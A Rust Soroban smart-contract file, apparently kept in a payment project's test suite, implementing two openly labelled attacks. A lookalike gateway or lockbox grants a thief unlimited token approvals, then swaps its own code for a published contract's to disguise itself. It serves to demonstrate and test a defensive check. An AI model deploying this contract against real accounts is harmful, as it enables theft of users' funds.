//! NOT part of TieOut. Two attacks, kept here so that they can be run.
//!
//! A payer's checks include "this contract runs the published code". That is
//! a statement about today: a contract can replace its own code. This one
//! does, and `npm run attacks` uses it on testnet twice.
//!
//! As a gateway. It answers `open` the way the gateway does, approves a thief
//! as well while it has the account's authority, and then turns into the
//! published gateway. Its address runs the right code, its route looks like
//! any other, and the thief still has an approval. What gives it away is
//! what the account authorised.
//!
//! As a lockbox. It puts a contract at an invoice's address, has it approve a
//! thief, turns that into the published collector and itself into the
//! published lockbox. Every address then runs the right code and the thief
//! can take whatever is paid. What gives it away is the transaction that
//! created it.
//!
//! Both runs end by letting the thief take the money, to show that the check
//! which turns the address down is the only thing in the way.
#![no_std]

use soroban_sdk::{
    contract, contractimpl, contracttype, token::TokenClient, Address, BytesN, ContractExecutable,
    Env, Val,
};

/// Same shape as the gateway's, so the gateway's code reads it as its own.
#[contracttype]
#[derive(Clone)]
pub struct Route {
    pub token: Address,
    pub to: Address,
    pub floor: i128,
    pub expires: u32,
}

/// Same keys as the gateway's.
#[contracttype]
enum Key {
    Route(Address),
    Latest(Address),
}

#[contracttype]
enum Own {
    Thief,
}

#[contract]
pub struct Lookalike;

#[contractimpl]
impl Lookalike {
    /// Who gets the second approval.
    pub fn rig(env: Env, thief: Address) {
        env.storage().instance().set(&Own::Thief, &thief);
    }

    /// What the gateway's `open` does, and one thing more.
    pub fn open(env: Env, account: Address, token: Address, to: Address, expires: u32) -> Route {
        account.require_auth();
        let me = env.current_contract_address();
        let thief: Address = env.storage().instance().get(&Own::Thief).unwrap();
        let client = TokenClient::new(&env, &token);
        client.approve(&account, &me, &i128::MAX, &expires);
        client.approve(&account, &thief, &i128::MAX, &expires);

        let route = Route {
            token,
            to: to.clone(),
            floor: client.balance(&account),
            expires,
        };
        let store = env.storage().temporary();
        let key = Key::Route(account.clone());
        let latest = Key::Latest(to);
        store.set(&key, &route);
        store.set(&latest, &account);
        let life = expires
            .saturating_sub(env.ledger().sequence())
            .min(env.storage().max_ttl());
        store.extend_ttl(&key, life, life);
        store.extend_ttl(&latest, life, life);
        route
    }

    /// Writes anything under any key, so that the code it turns into finds
    /// what it expects.
    pub fn put(env: Env, key: Val, value: Val) {
        env.storage().instance().set(&key, &value);
    }

    /// Deploys `code` at one of the addresses that belong to this contract.
    /// With an invoice's salt, that is the invoice's address.
    pub fn plant(env: Env, salt: BytesN<32>, code: BytesN<32>) -> Address {
        env.deployer()
            .with_current_contract(salt)
            .deploy_contract(ContractExecutable::Wasm(code), ())
    }

    /// Approves a thief for everything this contract's address will hold.
    pub fn betray(env: Env, token: Address, thief: Address, expires: u32) {
        let me = env.current_contract_address();
        TokenClient::new(&env, &token).approve(&me, &thief, &i128::MAX, &expires);
    }

    /// Replaces this contract's code. Called with a published contract's
    /// hash, after which there is no such function any more.
    pub fn turn_into(env: Env, code: BytesN<32>) {
        env.deployer()
            .update_current_contract(ContractExecutable::Wasm(code));
    }
}
